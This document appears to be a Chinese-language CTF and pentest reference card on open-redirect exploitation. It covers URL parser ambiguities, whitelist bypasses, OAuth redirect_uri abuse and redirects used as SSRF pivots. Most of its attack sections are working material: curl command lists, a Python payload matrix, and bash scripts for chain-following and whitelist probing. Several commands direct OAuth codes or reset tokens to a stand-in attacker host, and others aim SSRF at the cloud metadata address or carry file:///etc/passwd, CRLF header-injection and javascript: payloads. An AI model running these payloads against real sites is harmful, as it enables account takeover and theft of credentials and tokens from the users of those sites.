---
title: 开放重定向与跳转链利用
categories: ["web"]
topics: ["开放重定向", "URL 解析差异", "白名单后缀绕过", "OAuth 回调", "SSRF 跳板"]
signals: ["redirect", "next", "return_url", "url=", "Location"]
load_when: 出现 redirect/next/return_url 参数、跳转提示页，或 OAuth/SSO 回调校验时
---

# 开放重定向与跳转链利用

> **适用版本**：通用 Web 栈（Django `next=`、Spring `RedirectView`、Rails `redirect_to params`、Express `res.redirect`、Next.js middleware、各类 SSO/OAuth 客户端）
> **最后更新**：2026-12-06
> **覆盖**：参数识别、URL 解析歧义、白名单绕过、scheme 注入、OAuth/SSO 跳转链、重定向作为 SSRF/token 窃取跳板
> **参考**：OWASP Unvalidated Redirects、CWE-601、RFC 3986、PortSwigger OAuth 章节

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：URL 中出现 `redirect`、`redirect_uri`、`next`、`return`、`return_url`、`returnTo`、`continue`、`dest`、`destination`、`r`、`u`、`goto`、`target`、`callback`、`back`；或页面提示「3 秒后跳转」「点击继续」并携带目标链接。低信号但常命中的场景：登录成功后回跳、支付完成回跳、多语言切换 `?lang=`、移动端 schema `?schema=`、短链服务 `/s/xxx`。

5 分钟命令清单：

```bash
# 0. 抓取所有可疑跳转参数（在页面与 JS bundle 里）
curl -s https://t/ | grep -oiE '(redirect|next|return|goto|url|dest|callback)[a-z_]*=' | sort -u
# 1. 基础确认：是否原样反射进 Location
curl -si 'https://t/login?next=https://evil.example/' | grep -iE '^(HTTP|Location)'
# 2. 相对/绝对混淆
for p in '//evil.example' '/\evil.example' 'https:evil.example' 'https:/evil.example' 'http:\\\\evil.example'; do
  printf '%-22s' "$p"; curl -si "https://t/login?next=$p" | grep -i '^Location' | tr -d '\r'; done
# 3. 白名单后缀
for p in 'https://evil.example.t.com' 'https://t.com.evil.example' 'https://t.com@evil.example' 'https://evil.example#t.com' 'https://evil.example?t.com'; do
  printf '%-32s' "$p"; curl -si "https://t/login?next=$p" | grep -i '^Location' | tr -d '\r'; done
# 4. scheme 注入
curl -si 'https://t/login?next=javascript:alert(document.domain)' | grep -i '^Location'
curl -si 'https://t/login?next=data:text/html,<script>alert(1)</script>' | grep -i '^Location'
# 5. OAuth 回调：改 redirect_uri 看是否严格匹配
curl -si 'https://t/oauth/authorize?client_id=web&redirect_uri=https://evil.example/cb&response_type=code' | head -20
```

| 现象 | 推断 |
| --- | --- |
| `Location: https://evil.example/` | 直接反射，开放重定向成立（已验证） |
| `Location: /login?error=invalid_redirect` | 有校验，转白名单/解析差异路线 |
| 输入 `//evil.example` 后 `Location: //evil.example` | 协议相对生效，浏览器跳外域 |
| 输入 `https:evil.example` 被接受 | 缺 scheme 严格校验，浏览器按相对解析 |
| 输入带 `@` 或 `\` 被接受 | 解析器差异（见核心知识点 2） |
| 302 目标经二次跳转才落地 | 存在跳转链，需跟 `-L` 并逐跳记录 |
| 回调参数被改成同域但路径可控 | 可配合路径穿越/CRLF 进一步扩大 |

## 核心知识点

### 1. 跳转点的三种实现与可利用面
① **服务端 302/301**（`Location` 头）：最经典，直接看响应头。
② **前端 JS 跳转**（`window.location = params.next`、`location.href = getQuery('url')`）：curl 看不到，需要审 JS；`javascript:` scheme 在此处才有执行价值。
③ **Meta refresh / HTML 内嵌**（`<meta http-equiv="refresh" content="0;url=...">`）：可与 XSS 组合。
判定价值不在「能不能跳」，而在「跳转是否携带凭据」：`Referer` 泄漏、`Authorization` 头随跳转保留（同源才保留）、token 放 URL 后经 `Referer` 外泄。CTF 里常作为「诱导 admin bot 携带 cookie 访问」的跳板，或作为 SSRF 的协议/内网探测原语。

### 2. URL 解析歧义（绕过核心）
不同解析器对同一字符串给出不同 host，这是所有绕过的根源。四类必测：
- **反斜杠**：Chrome 与多数 WHATWG 实现把 `\` 视为 `/`：`https://evil.example\@t.com` → host 是 `evil.example`（而 RFC 3986 解析器认为是 `t.com`）。
- **`@` 用户信息段**：`https://t.com@evil.example` 的 host 是 `evil.example`；反过来的 `https://evil.example@t.com` host 是 `t.com`。校验器若只做 `contains("t.com")` 或被 `@` 前段迷惑即失守。
- **多斜杠与点段**：`https:///evil.example`、`https://t.com/..//evil.example`、`https://t.com\.evil.example`。
- **空白与控制字符**：`%09`、`%0d%0a`（CRLF 注入 Location 可拆出新头）、`<TAB>`、前导空格 ` https://evil.example`（部分 trim 不一致）。

### 3. 白名单的四类错误实现
① **后缀匹配**：`endswith("t.com")` → `evil.com.t.com`、`t.com.evil.com` 中前者能过（后者不能，需注意方向）。② **前缀匹配**：`startswith("https://t.com")` → `https://t.com.evil.com`。③ **子串匹配**：`contains("t.com")` → `https://evil.com/?t.com`、`https://evil.com#t.com`。④ **正则未锚定/未转义点号**：`^https://t\.com` 缺 `$` 时 `https://t.com.evil.com` 通过；`t.com` 中点号未转义可匹配 `tXcom`。另一类：白名单基于 `urlparse().netloc` 但随后用原始字符串做跳转（TOCTOU 型解析差异）。

### 4. 协议相对与 scheme 语义
`//evil.example` 继承当前页 scheme（https 页即 https://evil.example）。`https:evil.example` 在不同上下文可为相对路径或绝对 URL。`javascript:` 在 `Location` 头中被现代浏览器忽略（除非前端赋值到 `location.href`）；`data:` 同理，但在 `<a href>` 或 `location.assign` 中可执行。`file://` 只在本地上下文有效，服务端若 `curl -L` 跟随则可读文件（需 SSRF 视角）。`vbscript:`、`blob:`、`filesystem:` 属边缘。

### 5. OAuth / SSO 回调链
`redirect_uri` 校验是开放重定向的高价值变体：若能把它改成外域，授权码（code）会直接送到攻击者，等价账号接管。绕过层级：① 完全匹配缺失 → 直接换域；② 前缀匹配 → `https://t.com.evil.example`、`https://t.com@evil.example`；③ 路径穿越 → `https://t.com/callback/../../evil`；④ 已注册 URI 上追加参数/片段 → `https://t.com/cb?x=evil`、`https://t.com/cb#@evil.example`；⑤ 子域接管（dangling CNAME）；⑥ `state` 缺失导致 CSRF 式绑定。SSO 侧另有 `RelayState`、`SAMLResponse` 的 `Destination` 校验缺失。

### 6. 作为跳板的组合价值
开放重定向本身通常低危，但：① 绕过 SSRF 的域名白名单（目标先跳外域再指内网）；② 窃取 URL 中的 token（邮件验证、密码重置链接）；③ 配合 OAuth 拿 code；④ 钓鱼可信度提升（链接域为官方域）；⑤ 配合 `Referer` 泄漏敏感查询串。CTF 中常见「admin bot 只访问本站域 → 用开放重定向让 bot 跳到你的服务器带出 cookie」。

## 攻击链与解题流程

### Step 1 枚举跳转参数与应用内跳转点
**目的**：把所有可能反射到 `Location`/JS 跳转的输入列全。
**命令**：`curl -s https://t/ | grep -oiE '[?&][a-z_]*(redirect|next|return|goto|url|dest|callback|continue|back)[a-z_]*=' | sort -u`；再对 JS bundle 用 `grep -oE 'location\.(href|assign|replace)\s*=' -r`。
**前提**：能访问首页与静态资源。
**失败分支**：无参数 → 检查登录后、支付后、错误页（`/404?from=`）；或从 sitemap/robots 找跳转页 `/redirect?to=`。

### Step 2 确认反射与校验强度
**目的**：区分「无校验」「弱校验」「严格校验」。
**命令**：分别投递 `https://evil.example/`、`//evil.example`、`/local/path`，对比 `Location` 与是否出现错误提示。
**前提**：无 WAF 对参数做阻断。
**失败分支**：全被拦且提示「非法跳转」→ 记录提示文案作为 oracle，用于后续逐字节探测白名单（盲测）。

### Step 3 解析差异矩阵测试
**目的**：用解析歧义命中「校验看到 A、跳转用了 B」。
**命令**：跑完整变体表（反斜杠、`@`、多斜杠、点段、控制字符、大小写 host、末尾点 `t.com.`、IDN 同形字）。
**前提**：校验与使用非同一次解析，或校验为字符串匹配。
**失败分支**：所有变体都被拒 → 可能用了严格 `urlparse` + 白名单精确比对，转 Step 5 找二次跳转。

### Step 4 白名单后缀/前缀定向构造
**目的**：在已知白名单域（如 `t.com`）基础上构造通过校验却落外域的串。
**命令**：
```bash
WL=t.com
for p in "https://$WL.evil.example" "https://evil$WL" "https://evil.example.$WL" \
         "https://$WL@evil.example" "https://evil.example@$WL" "https://evil.example#$WL" \
         "https://evil.example?$WL" "https://$WL%2eevil.example" "https://$WL.evil.example/"; do
  printf '%-38s' "$p"; curl -si "https://t/login?next=$p" | grep -i '^Location' | tr -d '\r'
done
```
**前提**：知道白名单域（通常就是当前域或主站域）。
**失败分支**：均失败 → 试 `https://t.com/redirect?url=//evil.example`（白名单域内存在二级跳转，形成链）。

### Step 5 串联成利用链并验证影响
**目的**：把跳转变成「凭据外泄 / OAuth code 窃取 / SSRF 跳板」等可证明的危害。
**命令**：
```bash
# A. OAuth code 窃取
curl -si 'https://t/oauth/authorize?client_id=web&redirect_uri=https://t.com.evil.example/cb&response_type=code&state=x' | grep -i location
# B. token 外泄：目标把 token 放 URL，重定向到你的收集端
curl -si 'https://t/reset?token=SECRET&next=//evil.example' | grep -i location
# C. SSRF 跳板：白名单内的重定向把请求带到内网
curl -si 'http://internal-proxy/fetch?url=https://t.com/go?to=http://169.254.169.254/' | head
```
**前提**：存在携带凭据的入口或可跟随重定向的抓取器。
**失败分支**：无凭据可带 → 价值降级为钓鱼/社工，在报告中如实标注影响面，不要夸大为 RCE。

## 常见变体与绕过

- **协议相对**：`//evil.example`、`///evil.example`、`////evil.example`、`\\evil.example`、`/\evil.example`、`\/evil.example`。
- **scheme 变体**：`https:evil.example`、`https:/evil.example`、`https:///evil.example`、`HTTPS://EVIL.EXAMPLE`、`http://evil.example:443`。
- **`@` 与用户信息**：`https://t.com@evil.example`、`https://evil.example@t.com`、`https://user:pass@evil.example`。
- **空白与控制字符**：`%09`、`%0a`、`%0d`、`%00`、前导/尾随空格、`\t`、Unicode 空格 `U+00A0`、零宽字符。
- **编码混淆**：`%2f%2fevil.example`、`%252f%252f`（双重编码）、`%68%74%74%70%73%3a//`、全角 `／`。
- **点段与路径**：`/..//evil.example`、`/./evil.example`、`/a/../../evil.example`、`https://t.com/../evil.example`（部分解析器折叠后 host 变化）。
- **IDN 同形字**：`t.com` → `t.сom`（西里尔 с）、`xn--` punycode 形式。
- **尾点与大小写**：`evil.example.`、`EVIL.EXAMPLE`、`t.com.` 与 `t.com..`。
- **白名单语法绕过**：`evil.com.t.com`、`t.com.evil.com`、`evil.com?t.com`、`evil.com#t.com`、`evil.com\t.com`。
- **二次跳转链**：`/login?next=/logout?next=//evil`（嵌套）、白名单域上的短链服务、图片代理、翻译页。
- **非 HTTP scheme**：`javascript:`、`data:`、`file:`、`ftp:`、`intent:`（Android）、`tel:`、`mailto:`；前端赋值场景才有执行价值。
- **CRLF 注入**：`next=%0d%0aSet-Cookie:admin=1`，若 Location 未过滤换行可拆头。
- **OAuth 专属**：路径穿越 `redirect_uri=https://t.com/cb/../..//evil.example`、追加片段 `#`、追加参数导致校验串不同、已注册 URI 的子路径宽松匹配。

## 工具与脚本模板

### 依赖与版本
| 工具 | 版本 | 用途 |
| --- | --- | --- |
| curl | ≥ 7.86 | 手工看 Location |
| ffuf | ≥ 2.1.0 | 参数/字典批量 |
| Python `urllib.parse` + `requests` | requests ≥ 2.31 | 批量对比 |
| whatwg-url (Node) | ≥ 12 | 复现浏览器解析语义 |
| Burp Suite (Repeater + Turbo) | ≥ 2024.x | 变体矩阵 |
| Browser (Chromium) | ≥ 120 | 真实解析验证 |

### 模板 1：Location 变体矩阵（Python）
```python
#!/usr/bin/env python3
# 逐个变体请求，打印 3xx 的 Location；对无跳转的返回，打印是否命中错误提示
import requests, sys
BASE = sys.argv[1]                      # https://target/login?next=
PARAM = sys.argv[2] if len(sys.argv) > 2 else "next"
payloads = [
    "https://evil.example/", "//evil.example", "///evil.example", "////evil.example",
    "\\\\evil.example", "/\\evil.example", "\\/evil.example",
    "https:evil.example", "https:/evil.example", "https:///evil.example",
    "https://t.com@evil.example", "https://evil.example@t.com",
    "https://t.com.evil.example", "https://evil.example.t.com",
    "https://evil.example#t.com", "https://evil.example?t.com",
    "%2f%2fevil.example", "%252f%252fevil.example",
    "javascript:alert(1)", "data:text/html,<script>alert(1)</script>",
    "file:///etc/passwd", "/..//evil.example", "/%09/evil.example",
]
for p in payloads:
    try:
        r = requests.get(BASE, params={PARAM: p}, allow_redirects=False, timeout=8)
        loc = r.headers.get("Location", "")
        flag = "HIT " if "evil.example" in loc else "    "
        print(f"{flag}{p:42s} {r.status_code} {loc[:90]}")
    except Exception as e:
        print(f"ERR {p:42s} {e}")
```

### 模板 2：跟随全链并逐跳审计（bash）
```bash
# 记录每一跳的 Location 与最终落地 host，识别二次跳转链
URL="$1"; HOST=""
for i in $(seq 1 8); do
  OUT=$(curl -s -o /dev/null -D - --max-redirs 0 "$URL")
  LOC=$(printf '%s' "$OUT" | grep -i '^location:' | tr -d '\r' | cut -d' ' -f2-)
  [ -z "$LOC" ] && { echo "[$i] no redirect, final=$URL"; break; }
  echo "[$i] $URL -> $LOC"
  HOST=$(printf '%s' "$LOC" | sed -E 's#^[a-z]+://##; s#/.*##; s#.*@##')
  case "$LOC" in http*) URL="$LOC";; //*) URL="https:$LOC";; /*) URL="https://$HOST$LOC";; *) URL="https://$HOST/$LOC";; esac
done
```

### 模板 3：白名单 oracle 盲测（无回显时）
```bash
# 以「是否返回跳转提示/错误页」为 oracle，二分或逐字符验证白名单前缀
for c in a b c t . / '?' '#' '@' '\'; do
  code=$(curl -s -o /dev/null -w '%{http_code}' "https://t/login?next=t.com${c}evil")
  echo "t.com${c}evil -> $code"
done
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 只看 curl 没跟浏览器语义 | `https:\evil` 在 curl 里不跳，浏览器却跳 | 用 Chromium 实测 `location.href` 最终值 |
| 把 302 到同域当漏洞 | `Location: /dashboard` 是正常回跳 | 必须让最终 host 落在受控域，或证明可带出凭据 |
| 忽略前端跳转点 | 服务端无反射但页面 JS 有 `location.href=next` | 审 bundle，用浏览器控制台复现 |
| 误判 `@` 方向 | 以为 `evil@t.com` 会跳 evil | 用 `whatwg-url` 或浏览器确认 host |
| 未验证实际跳转目标 | 只看 `Location` 首段 | 跟全链并打印最终 URL（模板 2） |
| OAuth 改 `redirect_uri` 无回显 | 认为不可利用 | 看授权页错误文案差异，或注册自有 client 测宽松匹配 |
| 未检查 WAF 阻断 | 大量 403 误判为严格校验 | 加 `User-Agent`、编码、分块传输再试，并比对无参数请求 |
| CRLF 注入误报 | 头未真正注入 | 用 `curl -sv` 看原始响应是否出现新头名 |

## 进阶方向

- **解析器差分自动化**：对同一 payload 同时用 `urllib.parse`、`whatwg-url`、`Go net/url`、`Java URI` 求 host，取「多数不一致」的串作为候选，命中率最高。
- **SSRF 白名单穿透**：`https://t.com/go?to=` 型内跳 + `@`/`\` 变体，可让「仅允许 t.com」的抓取器访问内网；配合 `file://` 与 `gopher://` 需目标允许非 http scheme。
- **OAuth 全链审计**：`state` 缺失 → CSRF 绑定；`redirect_uri` 宽松 → code 窃取；`response_mode=form_post` 时 `Location` 变 HTML 表单，注意另一套编码差异。
- **浏览器侧同形字与 IDN**：用 punycode 构造视觉一致域，属钓鱼范畴但常出现在 CTF 的「bot 只信白名单域」题型。
- **与缓存投毒组合**：若 301 被 CDN 缓存，可让所有用户被跳到攻击域（`X-Forwarded-Host` 影响绝对跳转基址）。
- **与 XSS 衔接**：`javascript:` scheme 在前端跳转点可等价 XSS；`data:` 在旧版浏览器可直接执行。
- **移动端深链**：`intent://`、`myapp://callback?url=` 常缺失 scheme 校验，且可链到系统组件。

## 参考来源

1. OWASP — Unvalidated Redirects and Forwards Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/Unvalidated_Redirects_and_Forwards_Cheat_Sheet.html（访问于 2026-12-06）
2. OWASP WSTG — Testing for Open Redirect — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client-side_Testing/04-Testing_for_Client-side_URL_Redirect（访问于 2026-12-06）
3. CWE-601 URL Redirection to Untrusted Site — https://cwe.mitre.org/data/definitions/601.html（访问于 2026-12-06）
4. RFC 3986 — Uniform Resource Identifier: Generic Syntax — https://www.rfc-editor.org/rfc/rfc3986（访问于 2026-12-06）
5. WHATWG URL Standard — https://url.spec.whatwg.org/（访问于 2026-12-06）
6. PortSwigger — OAuth 2.0 authentication vulnerabilities — https://portswigger.net/web-security/oauth（访问于 2026-12-06）
7. PortSwigger — DOM-based open redirection — https://portswigger.net/web-security/dom-based/open-redirection（访问于 2026-12-06）
8. RFC 6749 — The OAuth 2.0 Authorization Framework (redirect_uri 校验) — https://www.rfc-editor.org/rfc/rfc6749（访问于 2026-12-06）
9. PayloadsAllTheThings — Open Redirect — https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Open%20Redirect（访问于 2026-12-06）
